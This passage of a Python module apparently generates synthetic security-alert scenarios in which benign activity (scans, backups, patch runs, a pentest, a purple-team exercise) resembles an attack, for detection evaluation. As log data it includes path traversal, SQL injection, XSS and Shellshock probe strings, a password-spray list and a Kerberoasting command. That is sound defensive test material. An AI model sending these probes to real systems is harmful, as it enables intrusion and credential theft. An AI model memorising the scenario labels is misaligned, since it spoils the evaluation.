"""The look-alike scenarios: benign activity that resembles an attack, and a
few attacks hidden in the same kind of activity.

Each function writes one case. Whether a change ticket exists is deliberately
uncorrelated with the label: many benign cases have none, and some malicious
cases sit inside an approved window.
"""

from __future__ import annotations

from collections.abc import Callable

from .lookalike import HOST_IP, WORKSTATIONS, Scenario, alert, email

DAY = 1440
ASM_IPS = [f"198.51.100.{n}" for n in range(40, 48)]
PENTEST_IPS = [f"203.0.113.{n}" for n in range(64, 72)]
MON_INTAKE = "intake.obsvendor.example"
PROD_APP = [
    "web-portal-01",
    "web-portal-02",
    "api-orders-01",
    "api-orders-02",
    "app-ledger-01",
    "app-hr-01",
]
WIN_SERVERS = [
    "app-ledger-01",
    "app-hr-01",
    "db-ledger-01",
    "fs-shared-01",
    "fs-shared-02",
    "jump-admin-01",
]
LINUX_SERVERS = [
    "web-portal-01",
    "web-portal-02",
    "api-orders-01",
    "api-orders-02",
    "db-orders-01",
    "db-orders-02",
    "dwh-core-01",
    "stg-portal-01",
    "stg-api-01",
]
PORTS = [22, 80, 135, 139, 443, 445, 1433, 3306, 3389, 5432, 5985, 8080, 8443]


def _finish(
    s: Scenario, host: str, *, picks: int = 4, exclude: tuple[str, ...] = ()
) -> Scenario:
    s.background()
    s.odd_noise(host, picks=picks, exclude=exclude)
    return s


def _scanner_sweep(
    s: Scenario,
    t0: float,
    src: str,
    targets: list[str],
    *,
    rule: str = "sec-scanner-internal",
    step: float = 0.04,
) -> float:
    t = t0
    for host in targets:
        for port in PORTS:
            open_port = s.rng.random() < 0.3
            s.fw(
                t,
                src,
                HOST_IP[host],
                port,
                action="allow" if open_port else "deny",
                rule=rule,
            )
            t += step
    return t


# ---------------------------------------------------------------- benign
def b01_internal_vuln_scan() -> Scenario:
    s = Scenario(
        "la_b01_internal_vuln_scan",
        "authorised_scanner",
        "benign",
        "Internal port sweep across production application subnet",
        "Horizontal Port Scan From Internal Host",
        "medium",
        "One internal address contacted 13 ports on 6 production application hosts within 4 minutes.",
        [("ip", "10.60.2.21"), ("host", "web-portal-01")],
        alert(9, 2, 20),
        "Source is vscan-02, inventoried as the internal vulnerability scanner, running as svc-vscan. The same "
        "sweep ran at the same hour 7 and 14 days earlier. No logon or execution follows. No ticket exists.",
    )
    for offset in (0, 7 * DAY, 14 * DAY):
        end = _scanner_sweep(s, -offset - 6, "10.60.2.21", PROD_APP)
        s.job(
            -offset - 6.5,
            "scanner_audit",
            "vscan-02",
            "svc-vscan",
            "scan job 'weekly-prod-app' started by schedule policy=credentialed-safe targets=10.30.5.0/24",
            job="weekly-prod-app",
            trigger="schedule",
        )
        s.job(
            end - offset * 0 + 0.5,
            "scanner_audit",
            "vscan-02",
            "svc-vscan",
            "scan job 'weekly-prod-app' finished hosts=6 findings_high=2",
            job="weekly-prod-app",
        )
        s.http(
            -offset - 3,
            "10.60.2.21",
            "web-portal-01",
            "/cgi-bin/test.cgi?x=%28%29+%7B",
            404,
            ua="vscan-engine/10.8",
            source="nginx_access",
        )
    return _finish(s, "web-portal-01")


def b02_external_asm() -> Scenario:
    s = Scenario(
        "la_b02_external_asm",
        "authorised_scanner",
        "benign",
        "Exploit-like requests against customer portal from external range",
        "Web Attack Pattern Burst",
        "high",
        "External addresses sent path traversal and injection-style requests to the customer portal.",
        [("ip", ASM_IPS[2]), ("host", "web-portal-01")],
        alert(10, 11, 5),
        "Requests come from the attack-surface-management vendor range listed in the asset inventory, carry its "
        "user agent and scan id header, repeat daily at the same time, and all fail (403/404). No ticket exists.",
        extra_assets=[
            (
                "asm-vendor-probes",
                "198.51.100.40/29",
                "n/a",
                "security-eng",
                "tier3_low",
                "external",
                "Contracted attack-surface monitoring service source range",
            )
        ],
    )
    paths = [
        "/../../etc/passwd",
        "/login?user=admin'--",
        "/api/v1/users?id=1+OR+1=1",
        "/.git/HEAD",
        "/actuator/env",
        "/server-status",
        "/api/v1/export?file=../../secrets.yml",
        "/console/",
    ]
    for offset in (0, DAY, 2 * DAY, 3 * DAY):
        for i, path in enumerate(paths):
            src = ASM_IPS[(i + offset // DAY) % len(ASM_IPS)]
            s.http(
                -offset - 9 + i * 0.5,
                src,
                f"portal.{'acme-corp.example'}",
                path,
                403 if i % 2 else 404,
                ua="AcmeSurfaceMonitor/3.2 (+scan-id asm-77120)",
                sev=2,
            )
        s.fw(
            -offset - 9.2,
            ASM_IPS[0],
            HOST_IP["web-portal-01"],
            443,
            rule="inbound-portal-https",
        )
    return _finish(s, "web-portal-01", exclude=("blocked_web_probes",))


def b03_nightly_db_backup() -> Scenario:
    s = Scenario(
        "la_b03_nightly_db_backup",
        "backup_replication",
        "benign",
        "Full database dump and large transfer from db-orders-02",
        "Database Dump Followed By Large Transfer",
        "high",
        "pg_dump of the orders database on db-orders-02 was followed by a 41 GB transfer to another host.",
        [("host", "db-orders-02"), ("user", "svc-bkp-core")],
        alert(11, 1, 40),
        "Nightly backup: bkp-core-01 logs in as svc-bkp-core, dumps on the replica and ships to bkp-vault-01 "
        "(internal). Same job, size and destination on the three previous nights. No ticket exists.",
        edr={
            "host": "db-orders-02",
            "isolated": False,
            "running_processes": ["postgres", "pg_dump", "sshd", "node_exporter"],
        },
    )
    for n, offset in enumerate((0, DAY, 2 * DAY, 3 * DAY)):
        size = 41_200_000_000 - n * 180_000_000
        s.job(
            -offset - 38,
            "backup_audit",
            "bkp-core-01",
            "svc-bkp-core",
            "backup job 'orders-db-nightly' started by schedule target=db-orders-02",
            job="orders-db-nightly",
        )
        s.ssh(-offset - 37.8, "db-orders-02", "svc-bkp-core", HOST_IP["bkp-core-01"])
        s.proc(
            -offset - 37.5,
            "db-orders-02",
            "svc-bkp-core",
            "pg_dump",
            "pg_dump -Fc -d orders -f /var/backups/orders.dump",
            parent="sshd",
            signer="PostgreSQL Global Development Group",
        )
        s.fileop(
            -offset - 12,
            "db-orders-02",
            "svc-bkp-core",
            "/var/backups/orders.dump",
            size=size,
            proc="pg_dump",
        )
        s.fw(
            -offset - 11,
            HOST_IP["db-orders-02"],
            HOST_IP["bkp-vault-01"],
            22,
            rule="backup-to-vault",
            sent=size,
            app="ssh",
        )
        s.job(
            -offset - 1,
            "backup_audit",
            "bkp-core-01",
            "svc-bkp-core",
            f"backup job 'orders-db-nightly' finished status=ok bytes={size} stored=bkp-vault-01:/vault/orders/",
            job="orders-db-nightly",
        )
    return _finish(s, "db-orders-02")


def b04_dc_promotion_replication() -> Scenario:
    s = Scenario(
        "la_b04_dc_promotion_replication",
        "backup_replication",
        "benign",
        "Directory replication request received by dc-core-01",
        "Directory Replication From Unusual Source",
        "high",
        "dc-core-01 served directory replication (GetNCChanges) to a source not seen replicating before.",
        [("host", "dc-core-01"), ("ip", "10.10.0.23")],
        alert(12, 19, 30),
        "The requester is DC-CORE-03$, the machine account of a domain controller promoted under an approved "
        "change in the same window; dcpromo activity by the identity engineer precedes it.",
        has_ticket=True,
    )
    s.change(
        "CHG-70412",
        "Promote dc-core-03 as third domain controller",
        "u.ferreira",
        ["dc-core-03", "dc-core-01"],
        ["u.ferreira", "DC-CORE-03$"],
        -120,
        120,
        artifacts=["ntds.dit initial replication", "SYSVOL"],
    )
    s.logon(
        -62,
        "dc-core-03",
        "u.ferreira",
        HOST_IP["jump-admin-01"],
        kind="remote_interactive",
    )
    s.proc(
        -58,
        "dc-core-03",
        "u.ferreira",
        "powershell.exe",
        "powershell.exe Install-ADDSDomainController -DomainName corp.acme.internal -InstallDns",
        parent="explorer.exe",
    )
    for i in range(6):
        s.ev(
            -30 + i * 4,
            "windows_security",
            "acct",
            "directory service access: DS-Replication-Get-Changes-All by DC-CORE-03$ from 10.10.0.23 on dc-core-01",
            device_hostname="dc-core-01",
            src_ip="10.10.0.23",
            dst_ip="10.10.0.21",
            actor_user_name="DC-CORE-03$",
            user_name="DC-CORE-03$",
            extra={"event_id": 4662, "access": "DS-Replication-Get-Changes-All"},
        )
        s.fw(
            -30 + i * 4,
            "10.10.0.23",
            "10.10.0.21",
            49155,
            rule="intra-dc-services",
            app="msrpc",
            sent=90_000_000,
        )
    return _finish(s, "dc-core-01")


def b05_storage_replication() -> Scenario:
    s = Scenario(
        "la_b05_storage_replication",
        "backup_replication",
        "benign",
        "High-volume object copy out of the orders archive bucket",
        "Anomalous Cloud Storage Read Volume",
        "medium",
        "A role read 18,400 objects from acme-orders-archive in 30 minutes.",
        [("user", "svc-repl-storage")],
        alert(13, 4, 10),
        "Reads are by the storage replication role through the storage service itself, writing to the "
        "organisation's own disaster-recovery bucket in a second region of the same account. The same batch "
        "ran on the two previous nights. No ticket exists.",
    )
    role = "arn:aws:sts::810000000001:assumed-role/svc-repl-storage/s3-replication"
    for offset in (0, DAY, 2 * DAY):
        for i in range(12):
            s.api(
                -offset - 30 + i * 2.5,
                "aws_cloudtrail",
                role,
                "s3.amazonaws.com",
                "GetObject",
                src="s3.amazonaws.com",
                resource="arn:aws:s3:::acme-orders-archive/2026/*",
                objects=1500 + i * 7,
            )
            s.api(
                -offset - 29.8 + i * 2.5,
                "aws_cloudtrail",
                role,
                "s3.amazonaws.com",
                "PutObject",
                src="s3.amazonaws.com",
                resource="arn:aws:s3:::acme-orders-archive-dr/2026/*",
                region="us-west-2",
                objects=1500 + i * 7,
            )
    return _finish(s, "dwh-core-01")


def b06_admin_service_restart() -> Scenario:
    s = Scenario(
        "la_b06_admin_service_restart",
        "admin_maintenance",
        "benign",
        "Remote service creation on fs-shared-01",
        "Remote Service Installation",
        "high",
        "A service was created remotely on fs-shared-01 and ran a command shell.",
        [("host", "fs-shared-01"), ("user", "a.lindqvist")],
        alert(14, 21, 15),
        "A systems administrator, from the administrator jump host, used a signed Sysinternals tool to restart "
        "the search indexer inside an approved maintenance window naming the host and account.",
        has_ticket=True,
        edr={"host": "fs-shared-01", "isolated": False},
    )
    s.change(
        "CHG-70533",
        "Rebuild search index on fs-shared-01",
        "a.lindqvist",
        ["fs-shared-01"],
        ["a.lindqvist"],
        -45,
        75,
        artifacts=["PSEXESVC", "wsearch restart"],
    )
    s.logon(
        -20,
        "jump-admin-01",
        "a.lindqvist",
        WORKSTATIONS["a.lindqvist"][1],
        kind="remote_interactive",
    )
    s.logon(-12, "fs-shared-01", "a.lindqvist", HOST_IP["jump-admin-01"])
    s.ev(
        -11.8,
        "windows_security",
        "acct",
        "service PSEXESVC installed on fs-shared-01 by a.lindqvist",
        sev=2,
        device_hostname="fs-shared-01",
        actor_user_name="a.lindqvist",
        src_ip=HOST_IP["jump-admin-01"],
        process_name="PSEXESVC.exe",
        extra={"event_id": 7045, "start_type": "demand"},
    )
    s.proc(
        -11.6,
        "fs-shared-01",
        "a.lindqvist",
        "cmd.exe",
        'cmd.exe /c "net stop wsearch && net start wsearch"',
        parent="PSEXESVC.exe",
    )
    s.proc(
        -11.2,
        "fs-shared-01",
        "a.lindqvist",
        "net.exe",
        "net start wsearch",
        parent="cmd.exe",
    )
    return _finish(s, "fs-shared-01")


def b07_oncall_dba_emergency() -> Scenario:
    s = Scenario(
        "la_b07_oncall_dba_emergency",
        "admin_maintenance",
        "benign",
        "After-hours table export and session kills on db-orders-01",
        "Off-Hours Database Administrative Activity",
        "high",
        "At 02:10 a user terminated database sessions on db-orders-01 and exported a table to /tmp.",
        [("host", "db-orders-01"), ("user", "c.marchetti")],
        alert(15, 2, 25),
        "The on-call DBA was paged for lock contention 12 minutes earlier, connected through the jump host, "
        "killed blocking sessions and saved a 3 MB diagnostic sample that never left the host. No change ticket "
        "exists; the page is the only record.",
    )
    s.ev(
        -27,
        "oncall_pager",
        "job",
        "incident PG-5531 triggered: orders-db lock wait p99 > 30s; paged on-call c.marchetti",
        sev=3,
        actor_user_name="c.marchetti",
        device_hostname="db-orders-01",
        extra={"incident": "PG-5531", "service": "orders-db"},
    )
    s.ev(
        -25,
        "oncall_pager",
        "job",
        "incident PG-5531 acknowledged by c.marchetti",
        actor_user_name="c.marchetti",
        extra={"incident": "PG-5531"},
    )
    s.okta(
        -24,
        "c.marchetti",
        "198.51.100.23",
        "user.authentication.sso",
        app="vpn",
        device="managed-laptop",
    )
    s.logon(
        -22, "jump-admin-01", "c.marchetti", "10.20.48.17", kind="remote_interactive"
    )
    s.ssh(-20, "db-orders-01", "c.marchetti", HOST_IP["jump-admin-01"])
    s.proc(
        -18,
        "db-orders-01",
        "c.marchetti",
        "psql",
        "psql -d orders -c \"select pg_terminate_backend(pid) from pg_stat_activity where wait_event_type='Lock' and state_change < now() - interval '5 min'\"",
        parent="bash",
        signer="PostgreSQL Global Development Group",
    )
    s.proc(
        -15,
        "db-orders-01",
        "c.marchetti",
        "psql",
        "psql -d orders -c \"\\copy (select * from pg_locks) to '/tmp/pg5531_locks.csv' csv\"",
        parent="bash",
        signer="PostgreSQL Global Development Group",
    )
    s.fileop(
        -14.9,
        "db-orders-01",
        "c.marchetti",
        "/tmp/pg5531_locks.csv",
        size=3_104_220,
        proc="psql",
    )
    s.ev(
        -4,
        "oncall_pager",
        "job",
        "incident PG-5531 resolved by c.marchetti: killed 14 blocked sessions from batch job",
        actor_user_name="c.marchetti",
        extra={"incident": "PG-5531"},
    )
    return _finish(s, "db-orders-01")


def _pipeline(
    s: Scenario,
    t0: float,
    runner: str,
    pipeline: str,
    secrets: list[str],
    *,
    env: str = "prod",
) -> None:
    sa = "svc-ci-runner@acme-build.iam.gserviceaccount.com"
    s.job(
        t0,
        "ci_audit",
        runner,
        "svc-ci-runner",
        f"pipeline {pipeline} job deploy-{env} started on {runner} ref=refs/tags/release",
        pipeline=pipeline,
        triggered_by="j.sorensen",
    )
    for i, name in enumerate(secrets):
        s.api(
            t0 + 0.3 + i * 0.1,
            "gcp_audit",
            sa,
            "secretmanager.googleapis.com",
            "AccessSecretVersion",
            src=HOST_IP[runner],
            resource=f"projects/acme-{env}/secrets/{name}/versions/latest",
            account=f"acme-{env}",
            region="us-east1",
            userAgent="ci-runner/17.4",
            pipeline=pipeline,
        )
    s.job(
        t0 + 6,
        "ci_audit",
        runner,
        "svc-ci-runner",
        f"pipeline {pipeline} job deploy-{env} succeeded",
        pipeline=pipeline,
    )


def b08_ci_release_secrets() -> Scenario:
    s = Scenario(
        "la_b08_ci_release_secrets",
        "ci_secrets",
        "benign",
        "Burst of secret reads by CI service account",
        "Secret Manager Access Spike",
        "high",
        "svc-ci-runner read 14 production secrets in under two minutes.",
        [("user", "svc-ci-runner"), ("host", "ci-build-02")],
        alert(16, 15, 45),
        "Reads come from a CI runner address, carry the pipeline id of a release deploy started by a build "
        "engineer, and match the secret set read by the two previous releases. No ticket exists.",
    )
    names = [
        f"orders-{n}"
        for n in (
            "db-url",
            "db-password",
            "jwt-signing",
            "stripe-key",
            "smtp",
            "redis",
            "s3-upload",
        )
    ] + [
        f"portal-{n}"
        for n in (
            "db-url",
            "db-password",
            "session-key",
            "oauth-client",
            "cdn-token",
            "sentry-dsn",
            "feature-flags",
        )
    ]
    _pipeline(s, -8, "ci-build-02", "rel-4412", names)
    _pipeline(s, -8 - 6 * DAY, "ci-build-01", "rel-4371", names)
    _pipeline(s, -8 - 13 * DAY, "ci-build-02", "rel-4330", names)
    return _finish(s, "ci-build-02")


def b09_ci_deploy_key_push() -> Scenario:
    s = Scenario(
        "la_b09_ci_deploy_key_push",
        "ci_secrets",
        "benign",
        "Deploy key read then outbound transfers from ci-build-03",
        "Credential Access Followed By Egress",
        "medium",
        "ci-build-03 read an SSH deploy key, then downloaded from and uploaded to external hosts.",
        [("host", "ci-build-03"), ("user", "svc-ci-runner")],
        alert(17, 10, 30),
        "A release build inside an approved release window: the runner reads its deploy key, pulls packages "
        "from the public package index and pushes the image to the internal registry.",
        has_ticket=True,
    )
    s.change(
        "CHG-70688",
        "Orders API release 8.14",
        "j.sorensen",
        ["ci-build-03", "api-orders-01", "api-orders-02"],
        ["svc-ci-runner", "j.sorensen"],
        -60,
        120,
        artifacts=["orders-api:8.14.0"],
    )
    s.job(
        -14,
        "ci_audit",
        "ci-build-03",
        "svc-ci-runner",
        "pipeline rel-4420 job build-image started on ci-build-03",
        pipeline="rel-4420",
    )
    s.fileop(
        -13.8,
        "ci-build-03",
        "svc-ci-runner",
        "/home/svc-ci-runner/.ssh/deploy_ed25519",
        op="read",
        proc="git",
    )
    s.proc(
        -13.7,
        "ci-build-03",
        "svc-ci-runner",
        "git",
        "git clone git@git.acme-corp.example:orders/api.git",
        parent="runner",
        signer="Ubuntu",
    )
    s.dns(-13, HOST_IP["ci-build-03"], "registry.pkg-index.example", "192.0.2.61")
    s.fw(-12.9, HOST_IP["ci-build-03"], "192.0.2.61", 443, sent=48_000, app="ssl")
    s.proc(
        -12.8,
        "ci-build-03",
        "svc-ci-runner",
        "curl",
        "curl -fsSL https://registry.pkg-index.example/orders-deps/lock.tgz -o deps.tgz",
        parent="sh",
        signer="Ubuntu",
    )
    s.fw(
        -6,
        HOST_IP["ci-build-03"],
        HOST_IP["artifact-reg-01"],
        443,
        sent=612_000_000,
        rule="ci-to-registry",
        app="docker-registry",
    )
    s.job(
        -5,
        "ci_audit",
        "ci-build-03",
        "svc-ci-runner",
        "pipeline rel-4420 pushed artifact-reg-01/orders-api:8.14.0",
        pipeline="rel-4420",
    )
    return _finish(s, "ci-build-03", exclude=("dev_curl_install",))


def b10_monitoring_agent_beacon() -> Scenario:
    s = Scenario(
        "la_b10_monitoring_agent_beacon",
        "agent_telemetry",
        "benign",
        "Fixed-interval HTTPS connections from api-orders-01",
        "Periodic Outbound Beacon",
        "medium",
        "api-orders-01 connected to the same external host every 60 seconds for 40 minutes.",
        [("host", "api-orders-01")],
        alert(18, 9, 40),
        "The connections are the monitoring agent (signed, run as svc-mon-agent) posting metrics to the vendor "
        "intake. Every Linux server in the estate shows the same interval to the same destination. No ticket exists.",
        edr={
            "host": "api-orders-01",
            "isolated": False,
            "process_tree": "systemd > obs-agent (svc-mon-agent, signed: Obsvendor Inc)",
        },
    )
    for host in LINUX_SERVERS:
        ip = HOST_IP[host]
        s.dns(-41, ip, MON_INTAKE, "192.0.2.141")
        span = 40 if host == "api-orders-01" else 12
        for i in range(span):
            s.fw(
                -span + i,
                ip,
                "192.0.2.141",
                443,
                sent=s.rng.randint(5_800, 6_400),
                app="ssl",
                rule="egress-monitoring",
            )
    s.proc(
        -200,
        "api-orders-01",
        "svc-mon-agent",
        "obs-agent",
        "/opt/obs-agent/bin/obs-agent run --interval 60",
        parent="systemd",
        signer="Obsvendor Inc",
    )
    return _finish(s, "api-orders-01", exclude=("long_cdn_name",))


def b11_edr_sensor_update() -> Scenario:
    s = Scenario(
        "la_b11_edr_sensor_update",
        "agent_telemetry",
        "benign",
        "Driver load and shell spawned by security agent on app-ledger-01",
        "Kernel Driver Load With Child Shell",
        "high",
        "A process on app-ledger-01 downloaded a binary, loaded a kernel driver and spawned cmd.exe.",
        [("host", "app-ledger-01")],
        alert(19, 13, 10),
        "It is the EDR sensor updating itself: signed updater, vendor CDN, and the same sequence on every "
        "Windows server within the same 20 minutes. No ticket exists.",
        edr={
            "host": "app-ledger-01",
            "isolated": False,
            "sensor_version_before": "7.18.2",
            "sensor_version_after": "7.19.0",
        },
    )
    for i, host in enumerate(WIN_SERVERS):
        t = -18 + i * 2.5 if host != "app-ledger-01" else -6
        ip = HOST_IP[host]
        s.dns(t, ip, "cdn.edrvendor.example", "192.0.2.77")
        s.fw(t + 0.1, ip, "192.0.2.77", 443, sent=4_000, app="ssl")
        s.proc(
            t + 0.3,
            host,
            "SYSTEM",
            "SensorUpdater.exe",
            "SensorUpdater.exe /quiet /target 7.19.0",
            parent="SensorSvc.exe",
            signer="EDR Vendor Ltd",
        )
        s.fileop(
            t + 0.6,
            host,
            "SYSTEM",
            "C:\\Windows\\System32\\drivers\\edrflt719.sys",
            proc="SensorUpdater.exe",
        )
        s.ev(
            t + 0.8,
            "crowdstrike_edr",
            "proc",
            f"driver load host={host} image=edrflt719.sys signer=EDR Vendor Ltd (WHQL)",
            sev=2,
            device_hostname=host,
            src_ip=ip,
            actor_user_name="SYSTEM",
            process_name="SensorUpdater.exe",
            file_name="edrflt719.sys",
            extra={"signed": True, "signer": "EDR Vendor Ltd"},
        )
        s.proc(
            t + 1.0,
            host,
            "SYSTEM",
            "cmd.exe",
            'cmd.exe /c "sc query SensorSvc"',
            parent="SensorUpdater.exe",
        )
    return _finish(s, "app-ledger-01")


def _pentest(s: Scenario, t0: float, src: str, host: str) -> None:
    for i, port in enumerate(PORTS):
        s.fw(
            t0 + i * 0.03,
            src,
            HOST_IP[host],
            port,
            action="allow" if port in (80, 443) else "deny",
            rule="inbound-staging",
        )
    for i, path in enumerate(
        [
            "/login?u=admin'+OR+'1'='1",
            "/api/v1/users?id=1+UNION+SELECT+null,version()--",
            "/api/v1/search?q=%3Cscript%3E",
            "/admin/",
            "/api/v1/users?id=1;WAITFOR+DELAY+'0:0:5'--",
        ]
    ):
        s.http(
            t0 + 1 + i * 0.3,
            src,
            "stg-portal.acme-corp.example",
            path,
            403 if i % 2 else 500,
            ua="sqlmap/1.8",
            sev=3,
        )


def b12_pentest_window() -> Scenario:
    s = Scenario(
        "la_b12_pentest_window",
        "pentest",
        "benign",
        "Port scan, SQL injection attempts and password spray on staging portal",
        "Multi-Stage Web Attack",
        "high",
        "One external address scanned stg-portal-01, sent SQL injection payloads and tried 9 accounts.",
        [("ip", PENTEST_IPS[1]), ("host", "stg-portal-01")],
        alert(20, 14, 30),
        "An approved penetration test: the source is in the tester range named in the change, the target is "
        "the in-scope staging portal, and the time is inside the window.",
        has_ticket=True,
    )
    s.change(
        "CHG-70790",
        "External penetration test of staging portal (sources 203.0.113.64/29)",
        "n.brandt",
        ["stg-portal-01", "stg-api-01"],
        ["pt-user-01", "pt-user-02"],
        -5 * 60,
        50 * 60,
        artifacts=["203.0.113.64/29", "sqlmap", "nmap"],
    )
    _pentest(s, -22, PENTEST_IPS[1], "stg-portal-01")
    for i, user in enumerate(
        [
            "pt-user-01",
            "pt-user-02",
            "admin",
            "test",
            "g.okonkwo",
            "i.novak",
            "s.nakata",
            "root",
            "support",
        ]
    ):
        s.http(
            -14 + i * 0.2,
            PENTEST_IPS[1],
            "stg-portal.acme-corp.example",
            f"/login (user={user})",
            401,
            method="POST",
            ua="hydra",
            sev=2,
        )
    return _finish(s, "stg-portal-01", exclude=("blocked_web_probes",))


def b13_purple_team_kerberoast() -> Scenario:
    s = Scenario(
        "la_b13_purple_team_kerberoast",
        "pentest",
        "benign",
        "Service ticket requests for many SPNs with RC4 encryption",
        "Possible Kerberoasting",
        "high",
        "One account requested RC4 service tickets for 11 service principals within a minute.",
        [("user", "redteam-svc"), ("host", "rt-lab-07")],
        alert(21, 15, 5),
        "A scheduled detection-validation exercise: the adversary emulation account, from the emulation "
        "workstation, inside an approved window that lists the technique. No follow-on logon uses the targeted accounts.",
        has_ticket=True,
        tactic_id="",
    )
    s.change(
        "CHG-70811",
        "Purple-team exercise: credential access detections (T1558.003)",
        "o.achebe",
        ["rt-lab-07"],
        ["redteam-svc", "o.achebe"],
        -90,
        150,
        artifacts=["Rubeus.exe", "kerberoast"],
    )
    s.logon(
        -30,
        "rt-lab-07",
        "o.achebe",
        WORKSTATIONS["o.achebe"][1],
        kind="remote_interactive",
    )
    s.proc(
        -6,
        "rt-lab-07",
        "redteam-svc",
        "Rubeus.exe",
        "Rubeus.exe kerberoast /rc4opsec /nowrap",
        parent="cmd.exe",
        signer=None,
        sev=4,
        path="C:\\exercise\\Rubeus.exe",
    )
    for i, spn in enumerate(
        [
            "MSSQLSvc/db-ledger-01",
            "HTTP/app-hr-01",
            "svc-ledger-app",
            "svc-partner-feed",
            "svc-bkp-core",
            "svc-patch-orch",
            "svc-ansible",
            "svc-iam-auto",
            "svc-mon-agent",
            "svc-pam-rotate",
            "svc-vscan",
        ]
    ):
        s.ev(
            -5.8 + i * 0.05,
            "windows_security",
            "auth",
            f"kerberos service ticket requested by redteam-svc for {spn} etype=0x17 from 10.60.2.77",
            sev=2,
            device_hostname="dc-core-01",
            src_ip="10.60.2.77",
            user_name="redteam-svc",
            actor_user_name="redteam-svc",
            extra={"event_id": 4769, "ticket_encryption": "0x17", "service": spn},
        )
    return _finish(s, "rt-lab-07")


def b14_windows_patch_run() -> Scenario:
    s = Scenario(
        "la_b14_windows_patch_run",
        "patch_orchestration",
        "benign",
        "Remote management fan-out with encoded PowerShell from patch-mgr-01",
        "Lateral Movement Via Remote Management",
        "high",
        "patch-mgr-01 opened remote management sessions to 6 servers and ran encoded PowerShell on each.",
        [("host", "patch-mgr-01"), ("user", "svc-patch-orch")],
        alert(22, 23, 40),
        "Monthly Windows patching: the patch orchestration account, from the patch server, to the hosts named "
        "in the approved change, running the signed installer.",
        has_ticket=True,
    )
    s.change(
        "CHG-70902",
        "February Windows cumulative updates",
        "b.oyelaran",
        WIN_SERVERS,
        ["svc-patch-orch"],
        -100,
        260,
        artifacts=["windows10.0-kb5051987-x64.msu", "PatchAgent.ps1"],
    )
    enc = "JABwAD0AJwBLAEIANQAwADUAMQA5ADgANwAnADsAIABJAG4AcwB0AGEAbABsAC0AUABhAHQAYwBoAA=="
    for i, host in enumerate(WIN_SERVERS):
        t = -34 + i * 5
        s.fw(
            t,
            HOST_IP["patch-mgr-01"],
            HOST_IP[host],
            5985,
            rule="patch-mgmt-winrm",
            app="winrm",
        )
        s.logon(t + 0.1, host, "svc-patch-orch", HOST_IP["patch-mgr-01"])
        s.proc(
            t + 0.3,
            host,
            "svc-patch-orch",
            "powershell.exe",
            f"powershell.exe -NoProfile -EncodedCommand {enc}",
            parent="wsmprovhost.exe",
        )
        s.proc(
            t + 0.9,
            host,
            "svc-patch-orch",
            "wusa.exe",
            "wusa.exe C:\\PatchCache\\windows10.0-kb5051987-x64.msu /quiet /norestart",
            parent="powershell.exe",
        )
    return _finish(s, "patch-mgr-01")


def b15_ansible_weekly_patch() -> Scenario:
    s = Scenario(
        "la_b15_ansible_weekly_patch",
        "patch_orchestration",
        "benign",
        "SSH fan-out with sudo package changes from ansible-ctl-01",
        "SSH Lateral Movement To Many Hosts",
        "medium",
        "ansible-ctl-01 opened SSH sessions to 9 Linux servers and ran privileged commands on each.",
        [("host", "ansible-ctl-01"), ("user", "svc-ansible")],
        alert(23, 3, 30),
        "Weekly unattended Linux patching from the configuration management controller as svc-ansible. The same "
        "fan-out ran at the same hour one and two weeks earlier. No ticket exists.",
    )
    for offset in (0, 7 * DAY, 14 * DAY):
        s.job(
            -offset - 24,
            "ansible_audit",
            "ansible-ctl-01",
            "svc-ansible",
            "playbook weekly-os-patch.yml started by timer inventory=linux-prod,linux-staging",
            playbook="weekly-os-patch.yml",
        )
        for i, host in enumerate(LINUX_SERVERS):
            t = -offset - 23 + i * 2
            s.ssh(t, host, "svc-ansible", HOST_IP["ansible-ctl-01"])
            s.proc(
                t + 0.2,
                host,
                "svc-ansible",
                "sudo",
                "sudo /bin/sh -c 'apt-get update -qq && apt-get -y upgrade --with-new-pkgs'",
                parent="sshd",
                signer="Ubuntu",
            )
        s.job(
            -offset - 3,
            "ansible_audit",
            "ansible-ctl-01",
            "svc-ansible",
            "playbook weekly-os-patch.yml finished ok=9 changed=7 failed=0",
            playbook="weekly-os-patch.yml",
        )
    return _finish(s, "ansible-ctl-01")


def b16_helpdesk_mfa_reset() -> Scenario:
    user, ip = "h.vasquez", WORKSTATIONS["h.vasquez"][1]
    s = Scenario(
        "la_b16_helpdesk_mfa_reset",
        "mfa_reset",
        "benign",
        "MFA factors reset for h.vasquez followed by new factor enrolment",
        "MFA Reset Followed By New Device",
        "high",
        "All MFA factors for h.vasquez were reset by an administrator and a new factor was enrolled 6 minutes later.",
        [("user", "h.vasquez")],
        alert(24, 10, 20),
        "The user asked for the reset from a signed-in session on their own workstation (helpdesk ticket raised "
        "by the user), a helpdesk analyst performed it, and enrolment and later sign-ins come from the same "
        "office address and managed device as the past week. No change ticket exists.",
    )
    for d in range(1, 6):
        s.okta(
            -d * DAY - 40,
            user,
            ip,
            "user.authentication.sso",
            app="mail",
            device="managed-laptop",
            asn="AS64500 acme-office",
        )
    s.okta(
        -31,
        user,
        ip,
        "user.authentication.sso",
        app="helpdesk-portal",
        device="managed-laptop",
        asn="AS64500 acme-office",
    )
    s.job(
        -29,
        "helpdesk_audit",
        WORKSTATIONS[user][0],
        user,
        "ticket HD-88214 opened by h.vasquez via portal: 'New phone, need authenticator moved'",
        ticket="HD-88214",
        channel="portal",
    )
    s.okta(
        -9,
        user,
        WORKSTATIONS["p.kaur"][1],
        "user.mfa.factor.reset_all",
        actor="p.kaur",
        sev=2,
        ticket="HD-88214",
    )
    s.okta(
        -3,
        user,
        ip,
        "user.mfa.factor.activate",
        factor="push",
        device="managed-laptop",
        asn="AS64500 acme-office",
    )
    s.okta(
        -2,
        user,
        ip,
        "user.authentication.sso",
        app="mail",
        device="managed-laptop",
        asn="AS64500 acme-office",
    )
    return _finish(s, WORKSTATIONS[user][0], exclude=("mfa_denied",))


def b17_bulk_mfa_migration() -> Scenario:
    s = Scenario(
        "la_b17_bulk_mfa_migration",
        "mfa_reset",
        "benign",
        "MFA factor deactivated for 18 users by one actor",
        "Mass MFA Factor Removal",
        "high",
        "One account deactivated an MFA factor for 18 users in 10 minutes.",
        [("user", "svc-iam-auto")],
        alert(25, 12, 10),
        "An approved authenticator migration: the identity automation account removes only the legacy SMS "
        "factor, each user already has a push factor, and the run comes from the identity automation host.",
        has_ticket=True,
    )
    s.change(
        "CHG-71015",
        "Retire SMS factor for sales, finance and marketing (wave 2)",
        "u.ferreira",
        ["pam-vault-01"],
        ["svc-iam-auto"],
        -60,
        180,
        artifacts=["sms factor deactivate"],
    )
    from .lookalike import PEOPLE

    targets = [
        p[0]
        for p in PEOPLE
        if p[1]
        in (
            "sales",
